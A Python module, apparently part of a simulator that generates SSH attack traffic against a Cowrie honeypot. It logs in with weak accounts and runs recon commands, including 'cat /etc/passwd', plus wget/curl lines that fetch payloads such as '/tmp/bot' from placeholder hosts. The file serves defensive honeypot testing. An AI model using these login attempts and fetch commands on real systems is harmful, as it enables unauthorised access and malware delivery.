"""SSH post-login recon against Cowrie: log in with a weak account, run one harmless recon command."""
from bots.common import SSH_ACCOUNTS, ssh_exec, ssh_session

ATTACK_TYPE = "ssh_postlogin"
DEFAULT_RATE = 0.5
TARGET_KEYS = ("ssh",)
EVENTS_PER_ACTION = 2.0  # login + command

COMMANDS = ["uname -a", "whoami", "id", "pwd", "ls", "ls -la /tmp", "cat /etc/passwd", "cat /proc/cpuinfo",
            "ps aux", "netstat -an", "ifconfig", "free -m", "df -h", "uptime", "w", "last", "crontab -l",
            "lscpu", "hostname", "cat /etc/issue", "which curl wget", "uname -m; nproc", "history"]
# Fetches point only at reserved names (RFC 2606), so nothing real is ever downloaded.
FETCHES = ["wget http://example.com/x", "curl -s http://example.com/setup.sh",
           "wget -q http://files.example/bot -O /tmp/bot", "curl http://update.example/a -o /tmp/a"]


def step(ctx):
    command = ctx.rng.choice(FETCHES if ctx.rng.random() < 0.15 else COMMANDS)
    with ssh_session(ctx, *ctx.rng.choice(SSH_ACCOUNTS)) as client:
        ssh_exec(ctx, client, command)
